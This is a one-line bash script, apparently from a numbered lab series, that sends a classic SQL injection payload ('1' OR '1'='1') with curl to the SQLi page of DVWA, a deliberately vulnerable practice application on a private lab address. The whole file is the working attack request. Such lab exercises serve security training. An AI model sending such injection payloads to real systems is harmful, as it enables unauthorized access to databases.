#!/bin/bash
# Ataque 3: SQLi contra DVWA
curl -v "http://192.168.174.133:8081/vulnerabilities/sqli/?id=1'+OR+'1'='1&Submit=Submit" -b "PHPSESSID=test; security=low"
